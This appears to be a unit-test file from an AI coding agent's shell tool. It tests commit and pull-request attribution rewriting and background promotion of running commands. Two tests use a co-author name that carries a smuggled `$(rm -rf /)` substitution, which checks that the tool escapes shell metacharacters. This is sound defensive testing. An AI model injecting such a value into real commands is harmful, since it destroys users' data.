      // Unescaped `$()`, backticks or `"` in the co-author name would break
      // the user-approved `git commit` or run as command substitution.
      it('should escape shell metacharacters in name/email', async () => {
        setCoAuthor('Bot $(rm -rf /) `eval` "danger"');

        const observedCmd = await spawnedCommand('git commit -m "msg"');
        // 日本語: 各メタ文字はエスケープされ、`-m "..."` の引用符の対は閉じたまま。
        // Each metacharacter is escaped, and the `-m "..."` pair stays closed.
        expectText(observedCmd, ['\\$', '\\`', '\\"']);
        expect(observedCmd).toMatch(/-m\s+".+"/s);
      });

      // 【補足】git notes に AI 帰属情報を書けなかったときの警告文の長さ制限を確認する。
      describe('attachCommitAttribution note failure warning', () => {
        //
        // 日本語
        // スケジューラのエラー関門が印付きの本文に対して解除されると（同一性チェックは追記の後に行われるので、増えた分を見ない）、
        // この警告がそのテキストの唯一の上限となる: 例外テキストは 120 文字に制限し、原因の全文はデバッグログに残す。
        // Once the scheduler's error gate stands down for the marked body (its
        // identity check runs after the appends, so it never sees the growth),
        // this warning is the only bound on that text: the exception text is
        // capped at 120 chars, the full cause stays in the debug log.
        it('caps the note-failure exception text at 120 characters', async () => {
          const longMessage = `notes exploded: ${'x'.repeat(300)}`;
          const result = await commitWithNoteFailure(longMessage);

          for (const text of [
            String(result.llmContent),
            shellResultText(result.returnDisplay),
          ]) {
            expectText(
              text,
              [`AI attribution note skipped: ${longMessage.slice(0, 120)}.`],
              [longMessage.slice(0, 200)],
            );
          }
        });
      });
    });

    // 【補足】`gh pr create --body "..."` の本文末尾に「Generated with Qwen Code」という帰属表示を自動追記する機能のテスト。
    // 本文が引数で直接渡される場合だけ書き換え、ファイル指定・--fill・エディタ入力の場合は触らない。
    describe('addAttributionToPR', () => {
      const ATTRIBUTION = 'Generated with Qwen Code';
      const runPr = (command: string) =>
        spawnedCommand(command, { waitForSpawn: true });
      const lastSpawnedCommand = () => {
        const calls = mockShellExecutionService.mock.calls;
        return calls[calls.length - 1]?.[0] as string;
      };

      //
      // 日本語
      // `--body-file`（ファイル）、`--fill`（コミットメッセージ）、素の `gh pr create`（エディタ）には本文の引数がない。
      // 書き換えるとユーザーのファイルを変更したりエディタの流れを壊したりするので、コマンドはそのままにし、
      // デバッグ警告（QWEN_DEBUG_LOG_FILE）でスキップしたことを示す。
      // `--body-file` (a file), `--fill` (commit messages) and bare `gh pr
      // create` (editor) have no body argv; rewriting would mutate the user's
      // file or break the editor flow, so the command is left untouched and a
      // debug warning (QWEN_DEBUG_LOG_FILE) surfaces the skip.
      it.each([
        ['--body-file', 'gh pr create --title "x" --body-file /tmp/body.md'],
        ['--fill', 'gh pr create --title "x" --fill'],
        ['no body flag (editor)', 'gh pr create --title "x"'],
      ])(
        'should leave gh pr create %s unchanged (non-inline-body flow)',
        async (_label, command) => {
          const observed = await runPr(command);
          expect(observed).toBe(command);
          expect(observed).not.toContain(ATTRIBUTION);
        },
      );

      it.each<[string, string, boolean]>([
        ...rowsOf(true, {
          // `gh pr new` is a documented alias for `gh pr create`, and `-b` for
          // `--body`; without explicit handling the rewrite silently misses
          // them.
          //
          // 日本語
          // `gh pr new` は公式に文書化された `gh pr create` の別名、`-b` は `--body` の短縮形。明示的に扱わないと、書き換えが黙って見逃す。
          'should append attribution to `gh pr new --body "..."` (alias form)':
            'gh pr new --title "x" --body "Summary"',
          'should append attribution to gh pr create -b "..." (short form)':
            'gh pr create --title "x" -b "Summary"',
          'should append attribution to gh pr create --body when pr enabled':
            'gh pr create --title "x" --body "Summary"',
          // `gh --repo owner/repo pr create` shifts pr/create past the fixed
          // `tokens[1]/tokens[2]` slots a literal-position check looks at.
          //
          // 日本語
          // `gh --repo owner/repo pr create` は pr/create を、固定位置を見る判定が参照する `tokens[1]/tokens[2]` より後ろへずらす。
          'should append attribution when gh has global flags before pr create':
            'gh --repo owner/repo pr create --title "x" --body "Summary"',
          // The common `--body=value` form; the old `\s+` separator missed it.
          // 日本語: よくある `--body=value` の形。旧来の `\s+` 区切りでは見逃していた。
          'should append attribution to --body="..." equals-sign form':
            'gh pr create --title "x" --body="Summary"',
        }),
        // Quoted "gh pr create" should not look like an executed PR command.
        // 日本語: 引用符で囲まれた "gh pr create" は、実行された PR コマンドとみなしてはならない。
        [
          'should NOT rewrite when gh pr create appears only inside quoted text',
          'echo "gh pr create --title x --body \\"Summary\\""',
          false,
        ],
      ])('%s', async (_title, command, attributed) => {
        await runPr(command);
        expectSpawned(
          attributed
            ? expect.stringContaining(ATTRIBUTION)
            : expect.not.stringContaining(ATTRIBUTION),
        );
      });

      //
      // 日本語
      // addCoAuthorToGitCommit と同じ `$(...)` での書き換え中止: ヒアドキュメント（heredoc）の本文に、置換の途中でトレーラーを差し込んではならない。
      // Same `$(...)` bailout as addCoAuthorToGitCommit: a heredoc
      // body must not have the trailer spliced in mid-substitution.
      it('should NOT rewrite --body that contains $(...) command substitution', async () => {
        const command =
          'gh pr create --title "x" --body "$(cat <<\'EOF\'\nSummary\nEOF\n)"';
        const observed = await runPr(command);
        expect(observed).toBe(command);
        expect(observed).not.toContain(ATTRIBUTION);
      });

      //
      // 日本語
      // セグメント単位で範囲を限定しないと、本文用の正規表現が同じ形をした curl の `-b "..."`（Cookie フラグ）に一致し、
      // そこへ帰属表示を注入して curl を壊してしまう。
      // Without segment scoping the body regex would match curl's same-shaped
      // `-b "..."` cookie flag and inject attribution there, breaking curl.
      it('should NOT match -b in earlier non-gh segments of a compound', async () => {
        const observed = await runPr(
          'curl -b "session=abc" https://example.com && gh pr create --title "x" --body "summary"',
        );
        // 日本語: curl の Cookie は保たれ、トレーラーは gh の --body に入る。
        // curl's cookie is preserved; the trailer lands in gh's --body.
        expect(observed).toContain('curl -b "session=abc"');
        expect(observed).toMatch(
          /gh pr create --title "x" --body "summary[\s\S]*Generated with Qwen Code"/,
        );
      });

      //
      // 日本語
      // 外側の `--body "..."` 内の `-b 'flag'` という記述を本文とみなしてはならない: トレーラーが本文の途中に入り、承認済みのコマンドを壊す。
      // addCoAuthorToGitCommit の入れ子一致チェックと同じ考え方。
      // A `-b 'flag'` mention inside the outer `--body "..."` must not be taken
      // as the body: the trailer would land mid-body, corrupting the approved
      // command. Mirrors addCoAuthorToGitCommit's nested-match check.
      it('should pick the OUTER --body when an inner -b appears in body text', async () => {
        await runPr(
          'gh pr create --title "x" --body "docs mention -b \'flag\' here"',
        );
        const cmd = lastSpawnedCommand();
        // 日本語: `flag` と `here` の間ではなく、外側の本文の閉じ `"` の後。
        // After the outer body's closing `"`, not between `flag` and `here`.
        expect(cmd).toMatch(
          /--body "docs mention -b 'flag' here[\s\S]*Generated with Qwen Code"/,
        );
        expect(cmd).not.toMatch(
          /-b 'flag[\s\S]*Generated with Qwen Code[\s\S]*' here"/,
        );
      });

      //
      // 日本語
      // gh は「最後の」`--body` を使う。最初のものに差し込むと帰属表示が黙って失われる。addCoAuthorToGitCommit の最後の一致を使う挙動と同じ。
      // gh uses the *last* `--body`; splicing into the first silently drops
      // attribution. Mirrors addCoAuthorToGitCommit's last-match behaviour.
      it('should target the LAST --body when gh pr create has multiple', async () => {
        await runPr(
          'gh pr create --title "x" --body "ignored" --body "real summary"',
        );
        const cmd = lastSpawnedCommand();
        expect(cmd).toMatch(
          /--body "ignored" --body "real summary[\s\S]*Generated with Qwen Code/,
        );
        expect(cmd).not.toMatch(
          /--body "ignored[\s\S]*Generated with Qwen Code[\s\S]*" --body/,
        );
      });

      it('should skip PR attribution when pr is off even if commit is on', async () => {
        // 日本語: commit と PR の切り替えは独立していなければならない。
        // Commit and PR toggles must be independent.
        (mockConfig.getGitCoAuthor as Mock).mockReturnValue({
          commit: true,
          pr: false,
          name: 'Qwen-Coder',
          email: 'qwen-coder@alibabacloud.com',
        });

        await runPr('gh pr create --title "x" --body "Summary"');

        expectSpawned(expect.not.stringContaining(ATTRIBUTION));
      });

      //
      // 日本語
      // 生成者名にエスケープされていない `"`、`$`、バッククォートがあると、承認済みの `gh pr create` を壊すか、コマンド置換として実行されてしまう。
      // 修正では、追記するテキストを周囲の引用符の種類に合わせてシェルエスケープする。
      // An unescaped `"`, `$` or backtick in the generator name would break
      // the approved `gh pr create` or run as command substitution; the fix
      // shell-escapes the appended text for the surrounding quote style.
      it('should escape generator names with shell metacharacters in double-quoted body', async () => {
        setCoAuthor('Bot $(rm -rf /) "danger" `eval`');
        // 日本語: 生成者名が帰属表示に入るのは shots > 0（プロンプト回数が 1 以上）のときだけ。
        // The generator name only reaches the attribution when shots > 0.
        CommitAttributionService.getInstance().incrementPromptCount();

        const observedCmd = await runPr(
          'gh pr create --title "x" --body "Summary"',
        );
        //
        // 日本語
        // 各メタ文字はエスケープされ、`--body` の引用符は閉じたまま（`s` フラグ: 帰属表示が改行を加えるため）。
        // Each metacharacter is escaped, and the `--body` quote still closes
        // (`s` flag: the attribution adds newlines).
        expectText(observedCmd, ['\\$', '\\"', '\\`']);
        expect(observedCmd).toMatch(/--body\s+".+"/s);
      });

      it('should escape single-quoted body containing apostrophes in generator name', async () => {
        setCoAuthor("O'Brien-Bot");
        CommitAttributionService.getInstance().incrementPromptCount();

        const observedCmd = await runPr(
          "gh pr create --title 'x' --body 'Summary'",
        );
        // 日本語: bash の閉じて・エスケープして・開き直す技法により、`'` の代わりに `'\''` になる。
        // The bash close-escape-reopen trick yields `'\''` in place of `'`.
        expect(observedCmd).toContain("O'\\''Brien-Bot");
      });

      //
      // 日本語
      // 既に bash の `'\''` 形式になっている本文は 1 つの引数: 帰属表示は最初の引用符区間の後ではなく、本文全体の後に追記される。
      // A body already in bash's `'\''` form is one argument: the attribution
      // appends after the full body, not after the first quote segment.
      it("should match the full body across '\\\\'' apostrophe escapes", async () => {
        const observed = await runPr(
          "gh pr create --title 'x' --body 'don'\\''t break me'",
        );
        expect(observed).toContain("don'\\''t break me");
        expect(observed).toMatch(
          /don'\\''t break me[\s\S]*Generated with Qwen Code/,
        );
      });
    });

    // 【補足】フォアグラウンド実行中のコマンドを Ctrl+B でバックグラウンドへ「昇格（promote）」させる機能のテスト（#3831 PR-2）。
    // 仕組み: execute() が昇格用の AbortController を UI に渡す（setPromoteAc）→ ユーザー操作で abort({kind:'background'}) →
    // サービスはプロセスを殺さずに結果を promoted: true で返す → ツールはレジストリに登録し、以降の出力をファイルへ流す。
    describe('foreground → background promote (#3831 PR-2)', () => {
      it("exposes a promote AbortController whose signal is wired into ShellExecutionService.execute's combined signal", async () => {
        //
        // 日本語
        // `setPromoteAbortControllerCallback` からコントローラを中断したら、それがサービスに届かなければならない。
        // instanceof の確認だけだと、shell.ts が `AbortSignal.any(...)` に `promoteAbortController.signal` を含め忘れても通ってしまい、
        // Ctrl+B のキー割り当てが黙って壊れる。
        // Aborting the controller from `setPromoteAbortControllerCallback`
        // must reach the service: instanceof alone passes if shell.ts omits
        // `promoteAbortController.signal` from `AbortSignal.any(...)`, silently
        // breaking the Ctrl+B keybind.
        const { promise, setPromoteAc } = executeWithPromote(
          build('npm run dev'),
        );
        resolveShellExecution({ pid: 12345 });
        await promise;

        expect(setPromoteAc.mock.calls).toEqual([
          [expect.any(AbortController)],
          [undefined],
        ]);
        const passedAc = setPromoteAc.mock.calls[0][0] as AbortController;
        expect(passedAc).toBeInstanceOf(AbortController);

        // 日本語: サービスに渡されたシグナル（第 4 引数）はコントローラに連動する。
        // The signal handed to the service (4th arg) follows the controller.
        const passedSignal = mockShellExecutionService.mock
          .calls[0][3] as AbortSignal;
        expect(passedSignal.aborted).toBe(false);
        passedAc.abort({ kind: 'background', shellId: 'bg_unit_test' });
        expect(passedSignal.aborted).toBe(true);
      });

      // 【補足】サービスが promoted: true を返したら、bg_xxx エントリをレジストリに登録し、昇格向けのツール結果を返すことを確認。
      it('registers a bg_xxx entry on `result.promoted: true` and returns promote-flavored ToolResult', async () => {
        const promise = build('tail -f /tmp/never.log').execute(
          mockAbortSignal,
        );
        // 日本語: サービスが昇格を通知する: スナップショットは準備済み、子プロセスはまだ生存中。
        // Service signals promote: snapshot ready, child still alive.
        resolveShellExecution({
          output: 'partial output before promote',
          exitCode: null,
          signal: null,
          aborted: false, // ← per #3831 design question 7 （#3831 の設計上の論点 7 による）
          promoted: true,
          pid: 99999,
        });
        const result = await promise;

        // 日本語: エントリは spawn の pid と昇格用 AbortController で登録される。
        // Entry registered with the spawn pid + promote AbortController.
        expect(registry.register).toHaveBeenCalledTimes(1);
        const entry = registeredEntry();
        expect(entry.command).toBe('tail -f /tmp/never.log');
        expect(entry.cwd).toBe('/test/dir');
        expect(entry.status).toBe('running');
        expect(entry.pid).toBe(99999);
        expect(entry.shellId).toMatch(/^bg_/);
        expect(entry.outputPath).toContain(entry.shellId);
        expect(entry.abortController).toBeInstanceOf(AbortController);

        //
        // 日本語
        // PR-2.5: スナップショットと昇格後のバイト列は 1 つのストリームを共有する（以前は writeFileSync でスナップショットのみ書く経路だった）。
        // PR-2.5: snapshot + post-promote bytes share one stream (formerly a
        // writeFileSync snapshot-only path).
        expect(fs.createWriteStream).toHaveBeenCalledWith(entry.outputPath, {
          flags: 'w',
        });
        const streamMock = (fs.createWriteStream as Mock).mock.results[0]
          ?.value as { write: Mock };
        expect(streamMock.write).toHaveBeenCalledWith(
          'partial output before promote',
        );

        //
        // 日本語
        // モデル向けの文言は /tasks・ダイアログ・task_stop を案内し、（#7626）executeBackground と同じステータスファイルによる
        // 生存確認の方法（バッファリング解除の助言を含む）を教える。文言同士がずれないようにするため。
        // Model copy points at /tasks / dialog / task_stop and (#7626) teaches
        // executeBackground's status-file liveness heuristic, unbuffering hint
        // included, so the copies cannot drift.
        expectText(result.llmContent, [
          `promoted to background as ${entry.shellId}`,
          `PID: 99999`,
          '/tasks',
          `task_stop({ task_id: '${entry.shellId}'`,
          `status file: ${entry.outputPath.replace(/\.output$/, '.status')}`,
          'Do NOT infer liveness from the output file',
          'python -u',
          'stdbuf -oL',
        ]);
        expect(shellResultText(result.returnDisplay)).toContain(
          `Promoted to background: ${entry.shellId}`,
        );
        // 日本語: `error` はない: 昇格は成功扱い（#3831 の設計上の論点 7 / @tanzhenxin による PR-1 のレビュー）。
        // No `error`: promote is success-shaped (#3831 design question 7 /
        // @tanzhenxin's PR-1 review).
        expect(result.error).toBeUndefined();
        expect(result.keptWhenCancelled).toBeUndefined();
      });

      // 【補足】ユーザーのメッセージを LLM に届けるために昇格した場合（forUserMessage）、その理由を明記し、
      // onRegistered コールバックで登録 ID を通知することを確認。
      it('reports the registered id and says why when moved for a user message', async () => {
        const { promise, setPromoteAc } = executeWithPromote(build('npm test'));
        const onRegistered = vi.fn((shellId: string) =>
          expect(shellId).toBe(registeredEntry().shellId),
        );
        await vi.waitFor(() => expect(setPromoteAc).toHaveBeenCalledTimes(1));
        (setPromoteAc.mock.calls[0][0] as AbortController).abort({
          kind: 'background',
          forUserMessage: true,
          onRegistered,
        });
        resolveShellExecution({
          output: '',
          exitCode: null,
          signal: null,
          aborted: false,
          promoted: true,
          pid: 4242,
        });
        const result = await promise;

        const { shellId, outputPath } = registeredEntry();
        expect(onRegistered).toHaveBeenCalledExactlyOnceWith(shellId);
        expectText(result.llmContent, [
          `Foreground command "npm test" was moved to the background as ${shellId}, without being interrupted, so that a message from the user could reach you.`,
          `Output snapshot at promote time saved to: ${outputPath}`,
          `task_stop({ task_id: '${shellId}' })`,
        ]);
        // 日本語: プロセスは動き続けるので、呼び出しがキャンセルされてもこの結果は保持される。
        // The process keeps running, so a cancelled call keeps this result.
        expect(result.keptWhenCancelled).toBe(true);
      });

      // 【補足】プロセスが存在しない（pid なし）シェルでは昇格を提供しないことを確認。
      it('does not offer promotion for a shell that has no process', async () => {
        //
        // 日本語
        // PTY の容量超過による拒否では、ハンドルは pid なしで、中断されていない完了済みの結果として resolve される: 移すものが何もない。
        // A PTY capacity refusal resolves the handle without a pid and with a
        // settled, non-aborted result: there is nothing to move.
        mockShellExecutionService.mockImplementationOnce(() => ({
          pid: undefined,
          result: Promise.resolve(
            shellResult({ output: '', exitCode: 1, aborted: false }),
          ),
        }));
        const { promise, setPromoteAc } = executeWithPromote(build('npm test'));
        await promise;

        expect(setPromoteAc).not.toHaveBeenCalled();
      });

      it('aborting entry.abortController kills the child via SIGTERM/SIGKILL and marks the registry entry cancelled', async () => {
        //
        // 日本語
        // `task_stop bg_xxx`（`registry.requestCancel` → `entry.abortController.abort()`）は子プロセスを殺し、エントリを 'cancelled' にしなければならない。
        // 新しいコントローラかどうかの確認だけでは、殺す処理まではカバーしない。
        // `task_stop bg_xxx` (`registry.requestCancel` →
        // `entry.abortController.abort()`) must kill the child and mark the
        // entry 'cancelled'; the fresh-controller check doesn't cover killing.
        fakeTimers();
        const processKillSpy = spyKill();
        await runPromoted('tail -f /tmp/never.log', 55555);

        const entry = registeredEntry();
        entry.abortController.abort();
        //
        // 日本語
        // cancelChild はマイクロタスクで SIGTERM を送り、PROMOTE_CANCEL_SIGKILL_TIMEOUT_MS（200ms）後に SIGKILL + キャンセルを行う。
        // 【補足】process.kill に負の PID を渡すと、プロセスグループ全体（子の子まで）にシグナルを送る。
        // cancelChild sends SIGTERM in a microtask, then SIGKILL + cancel after
        // PROMOTE_CANCEL_SIGKILL_TIMEOUT_MS (200ms).
        await Promise.resolve();
        expect(processKillSpy).toHaveBeenCalledWith(-55555, 'SIGTERM');
        await vi.advanceTimersByTimeAsync(250);
        expect(processKillSpy).toHaveBeenCalledWith(-55555, 'SIGKILL');
        //
        // 日本語
        // SIGKILL 直後に 'cancelled' にするので、/tasks は（存在しない）決着経路を待たずにユーザーの意図を反映する。
        // 'cancelled' right after SIGKILL, so /tasks reflects user intent
        // without waiting for the (non-existent) settle path.
        expect(registry.cancel).toHaveBeenCalledWith(
          entry.shellId,
          expect.any(Number),
        );
      });

      it("entry.abortController is a FRESH controller (not the already-aborted promote controller) so task_stop's abort() actually fires kill listeners", async () => {
        //
        // 日本語
        // 実際のバグの退行防止: 昇格を起こした `promoteAbortController` を使い回すと、中断済みの状態で登録されるので
        // task_stop の `abort()` は何もしない。受け渡しでサービスのリスナーは外れているので、子プロセスは task_stop 後も永久に生き残ってしまう。
        // Real-bug regression: reusing the `promoteAbortController` that
        // triggered the promote registers it already aborted, so task_stop's
        // `abort()` is a no-op; with the service's listener detached by the
        // handoff, the child would survive task_stop forever.
        await runPromoted('tail -f /tmp/never.log', 77777);

        expect(registeredEntry().abortController.signal.aborted).toBe(false);
      });

      // 【補足】スナップショットの書き込みに失敗しても、レジストリへの登録は行われることを確認。
      it('survives a snapshot write failure — registry entry still registered', async () => {
        vi.mocked(fs.writeFileSync).mockImplementation(() => {
          throw new Error('ENOSPC: no space left on device');
        });
        const result = await runPromoted(
          'tail -f /tmp/never.log',
          88888,
          'pre-promote',
        );

        //
        // 日本語
        // 書き込み失敗はログに出して握りつぶす: エントリはそれ単体で有用であり、ファイルは調査用の窓口であって正本（source of truth）ではない。
        // The write failure is logged + swallowed: the entry is useful on its
        // own; the file is the inspection surface, not the source of truth.
        expect(registry.register).toHaveBeenCalledTimes(1);
        expect(result.llmContent).toContain('promoted to background');
      });

      it('entry.command holds the post-co-author-rewrite form (commandToExecute), not raw params.command', async () => {
        //
        // 日本語
        // #3894 のレビュー: `entry.command` は `this.params.command` を使っていたため、addCoAuthorToGitCommit() が `git commit -m` を
        // 書き換えた後に実際に実行されたものと食い違っていた。/tasks は OS が実際に実行したものを表示しなければならない。
        // #3894 review: `entry.command` used `this.params.command`, diverging
        // from what ran once addCoAuthorToGitCommit() rewrote a `git commit -m`;
        // /tasks must show what the OS actually executed.
        const rawCommand = 'git commit -m "feat: ship promote"';
        const result = await runPromoted(rawCommand, 33333);

        const commandPassedToService = mockShellExecutionService.mock
          .calls[0][0] as string;
        expect(commandPassedToService).not.toBe(rawCommand); // sanity: rewrite happened （健全性確認: 書き換えが行われた）
        expect(commandPassedToService).toContain('Co-authored-by');

        const entry = registeredEntry();
        expect(entry.command).toBe(commandPassedToService);
        expect(entry.command).not.toBe(rawCommand);
        // 日本語: llmContent も同じ形を参照するので、モデルが見る状態は一貫する。
        // llmContent references the same form, so the model sees consistent state.
        expect(result.llmContent).toContain(commandPassedToService);
      });

      it('rethrows + kills child when mkdirSync(outputDir) throws — no orphan zombie', async () => {
        //
        // 日本語
        // #3894 での @tanzhenxin のレビュー: mkdirSync が try/catch の前で実行されていたため、書き込めない出力ディレクトリ
        // （読み取り専用マウント、サンドボックスの権限、メタデータでの ENOSPC）では kill リスナーを接続する前に reject し、
        // セッション終了まで子プロセスが孤児（orphan）になっていた。現在は: 例外を再送出し、かつ即座に SIGTERM を送る。
        // @tanzhenxin's review on #3894: mkdirSync ran before any try/catch, so
        // an unwritable output dir (read-only mount, sandbox perms, ENOSPC on
        // metadata) rejected before the kill listener was wired, orphaning the
        // child until session end. Now: re-raised AND SIGTERM right away.
        const processKillSpy = spyKill();
        vi.mocked(fs.mkdirSync).mockImplementation(() => {
          throw new Error('EROFS: read-only file system');
        });

        await expect(
          runPromoted('tail -f /tmp/never.log', 22222),
        ).rejects.toThrow('EROFS');
        // 日本語: SIGTERM は例外の後に同期的に送られる — 偽タイマーは不要。
        // SIGTERM is sync after the throw — no fake timers needed.
        expect(processKillSpy).toHaveBeenCalledWith(-22222, 'SIGTERM');
      });

      it('promote-refused race (aborted: true, promoted: false after promote signal) is reported as benign race, not "Command timed out"', async () => {
        //
        // 日本語
        // #3894 での @tanzhenxin のレビュー: Ctrl+B（PR-3）は子プロセス終了の直後に昇格の中断を発火し得る。競合のガードが拒否し、
        // `aborted: true, promoted: false` になる。昇格シグナルをタイムアウト判定の材料から除外しないと、これが「Command timed out」と読まれてしまう。
        // @tanzhenxin's review on #3894: Ctrl+B (PR-3) can fire the promote
        // abort just after the child ended; the race guard refuses, giving
        // `aborted: true, promoted: false`. Unless the promote signal is left
        // out of the timeout discriminator, that reads "Command timed out".
        const { promise, setPromoteAc } = executeWithPromote(build('sleep 1'));
        await Promise.resolve();
        const promoteAc = setPromoteAc.mock.calls[0]?.[0] as
          | AbortController
          | undefined;
        expect(promoteAc).toBeInstanceOf(AbortController);
        promoteAc!.abort({ kind: 'background', shellId: 'bg_late' });
        resolveShellExecution({
          output: 'oops too late\n',
          exitCode: null,
          aborted: true,
          promoted: false,
          pid: 33333,
        });
        const result = await promise;

        //
        // 日本語
        // 「タイムアウト」ではない: 無害な競合であることを説明するので、エージェントがキャンセル・タイムアウトとして再試行することはなく、出力も保持される。
        // Not "timed out": the benign race is explained so the agent doesn't
        // retry it as a cancellation/timeout, and the output is preserved.
        expectText(
          String(result.llmContent),
          ['Command finished before the background-promote', 'oops too late'],
          ['timed out'],
        );
        expect(result.returnDisplay).toMatchObject({ outcome: 'completed' });
        // 日本語: タイムアウトでも、拒否された昇格でも、返却された中断（interruption）ではない。
        // Neither a timeout nor a refused promote is a returned interruption.
        expect(result.interruptedBeforeCompletion).toBeUndefined();
      });

      it('rethrows + kills child when registry.register throws — no orphan zombie', async () => {
        //
        // 日本語
        // #3894 のレビュー: register は現状では内部的に安全（Map.set + emit）だが、例外を投げる実装になると、既に切り離された子プロセスが孤児になる。
        // 例外は再送出され、かつ子プロセスはエントリの abort リスナー経由で SIGTERM を受け取る。
        // #3894 review: register is internally safe today (Map.set + emit),
        // but a throwing implementation would orphan the already-detached
        // child. The throw is re-raised AND the child gets SIGTERM via the
        // entry's abort listener.
        fakeTimers();
        const processKillSpy = spyKill();
        registry.register.mockImplementation(() => {
          throw new Error('boom: registry borked');
        });

        // 日本語: 呼び出し元へ再送出される（スケジューラはツールエラーとして表に出す）。
        // Re-thrown to the caller (the scheduler surfaces it as a tool error).
        await expect(
          runPromoted('tail -f /tmp/never.log', 44444),
        ).rejects.toThrow('boom: registry borked');

        //
        // 日本語
        // catch 経路が entryAc.abort() → cancelChild → SIGTERM を発火し、200ms のタイマー後に SIGKILL を送った。
        // The catch path fired entryAc.abort() → cancelChild → SIGTERM, then
        // SIGKILL after the 200ms timer.
        await Promise.resolve();
        expect(processKillSpy).toHaveBeenCalledWith(-44444, 'SIGTERM');
        await vi.advanceTimersByTimeAsync(250);
        expect(processKillSpy).toHaveBeenCalledWith(-44444, 'SIGKILL');
      });
    });

    // 【補足】PR-2.5: 昇格「後」の出力ストリーム（onData でファイルへ追記）と、子プロセスの自然終了時の決着（onSettle で
    // レジストリを completed/failed に遷移）のテスト。wave-2/3/4 は過去のレビューで見つかったバグの退行防止テスト。
    describe('foreground → background promote PR-2.5 (post-promote stream + natural-exit settle)', () => {
      // 【補足】Parameters<F>[0] は関数型 F の第 1 引数の型を取り出すユーティリティ型。Required<T> は全プロパティを必須にする。
      type SettleInfo = Parameters<Required<PostPromote>['onSettle']>[0];

      /** A settle event: exit `exitCode` (no signal by default) at `endTime`. （決着イベント: `endTime` 時点で `exitCode`（既定ではシグナルなし）で終了。） */
      const settled = (
        endTime: number,
        exitCode: number | null = 0,
        signal: SettleInfo['signal'] = null,
      ): SettleInfo => ({ exitCode, signal, endTime });

      /** Makes the next spawn promote with the child already settled, before the promote resolves. （次の spawn を、昇格が resolve する前に子プロセスが既に決着した状態で昇格させる。） */
      const mockSettledSpawn = (
        pid: number,
        output: string,
        endTime: number,
        exitCode = 0,
      ) =>
        mockPromotedSpawn(pid, output, (postPromote) =>
          postPromote?.onSettle?.(settled(endTime, exitCode)),
        );

      /** Asserts the registered entry completed (exit 0) at `endTime`. （登録されたエントリが `endTime` に（exit 0 で）完了したことを検証する。） */
      const expectCompleted = (endTime: number) =>
        expect(registry.complete).toHaveBeenCalledWith(
          registeredEntry().shellId,
          0,
          endTime,
        );

      /** Asserts the model copy reports the child as already exited with `status`. （モデル向けの文言が、子プロセスを `status` で終了済みと報告していることを検証する。） */
      const expectExitedCopy = (result: ToolResult, status: string) =>
        expectText(
          result.llmContent,
          [`Status: ${status}.`, 'already exited'],
          ['Status: running.', 'task_stop({'],
        );

      /** Installs a stream whose 'error' listeners are captured and whose 'finish' never fires. （'error' リスナーを捕まえ、'finish' が決して発火しないストリームを設定する。） */
      const installErroringStream = () => {
        const errorListeners: Array<(err: Error) => void> = [];
        installWriteStream({
          on: vi.fn((event: string, handler: (err: Error) => void) => {
            if (event === 'error') errorListeners.push(handler);
          }),
          once: vi.fn(),
        });
        return errorListeners;
      };
      const diskFull = () =>
        Object.assign(new Error('disk full'), { code: 'ENOSPC' });

      it('post-promote bytes APPEND to bg_xxx.output via write stream (do NOT overwrite snapshot)', async () => {
        //
        // 日本語
        // PR-2.5 のストリーム転送: 最初にスナップショットが書かれ、昇格後のチャンクは `stream.write` を通じて FIFO 順に続く。
        // 以前はファイルが昇格時点で固まり、ライブ更新が /tasks に届かなかった。
        // PR-2.5 stream redirect: the snapshot lands first, post-promote chunks
        // follow through `stream.write` in FIFO order. Before, the file froze
        // at promote time and live updates never reached /tasks.
        const writeStreamMock = installWriteStream();
        await runPromoted('tail -f /tmp/never.log', 11111, 'initial-snapshot');

        //
        // 日本語
        // 上書きモードで開くので、同じ shellId の古いファイルがあっても（randomBytes を使うのでまず起きないが）新規に始まる。
        // Opened in overwrite mode, so a stale file under the same shellId
        // (vanishingly unlikely given randomBytes) starts fresh.
        expect(fs.createWriteStream).toHaveBeenCalledWith(
          registeredEntry().outputPath,
          { flags: 'w' },
        );
        expect(writeStreamMock.write).toHaveBeenNthCalledWith(
          1,
          'initial-snapshot',
        );
      });

      it('clean PTY exit transitions the registry entry to "completed" (exitCode 0, signal 0)', async () => {
        //
        // 日本語
        // PR-2.5 の決着経路: 終了（0、node-pty の正常時シグナル 0）で `registry.complete(shellId, 0, ...)` を実行し、ストリームを閉じる。
        // モックのサービスは onSettle を発火しないので、テストが駆動する。
        // PR-2.5 settle path: an exit (0, node-pty's clean signal 0) runs
        // `registry.complete(shellId, 0, ...)` and closes the stream. The mocked
        // service never fires onSettle, so the test drives it.
        const writeStreamMock = installWriteStream();
        await runPromoted('sleep 1', 22222);

        // 日本語: フォアグラウンドの execute は常に postPromote を渡す（PR-2.5 以降）。
        // Foreground execute always passes postPromote (post-PR-2.5).
        const opts = mockShellExecutionService.mock.calls[0][6] as {
          postPromote?: PostPromote;
        };
        expect(opts?.postPromote?.onSettle).toBeDefined();
        opts.postPromote!.onSettle!(settled(1700000000000, 0, 0));

        expectCompleted(1700000000000);
        expect(writeStreamMock.end).toHaveBeenCalled();
      });

      it('non-zero exit / signal / error all transition entry to "failed" with descriptive message', async () => {
        // 日本語: 失敗パターンの判定表。
        // The failure-mode decision table.
        await runPromoted('cmd', 33333);
        const onSettle = spawnedOnSettle();
        const { shellId } = registeredEntry();
        const expectFailed = (message: string, endTime: number) =>
          expect(registry.fail).toHaveBeenCalledWith(shellId, message, endTime);

        onSettle({ exitCode: 137, signal: null, endTime: 1 });
        expectFailed('Exited with code 137', 1);

        // 日本語: シグナルで殺された（exitCode なし）。
        // Signal-killed (no exitCode).
        onSettle({ exitCode: null, signal: 15, endTime: 2 });
        expectFailed('Terminated by signal 15', 2);

        // 日本語: node-pty は非 0 のシグナルと一緒に exitCode 0 を保持することがある。
        // node-pty can preserve exitCode 0 alongside a non-zero signal.
        onSettle({ exitCode: 0, signal: 15, endTime: 2.5 });
        expectFailed('Terminated by signal 15', 2.5);

        // 日本語: spawn 側のエラー → err.message で fail。
        // Spawn-side error → fail with err.message.
        onSettle({
          exitCode: null,
          signal: null,
          error: new Error('ENOENT'),
          endTime: 3,
        });
        expectFailed('ENOENT', 3);
      });

      // 【補足】child_process 経由ではシグナルが文字列（'SIGTERM'）で届く。これも失敗として扱うことを確認。
      it('treats a child-process signal string as a failed settle', async () => {
        await runPromoted('cmd', 33334);
        spawnedOnSettle()({ exitCode: null, signal: 'SIGTERM', endTime: 3.5 });

        expect(registry.fail).toHaveBeenCalledWith(
          registeredEntry().shellId,
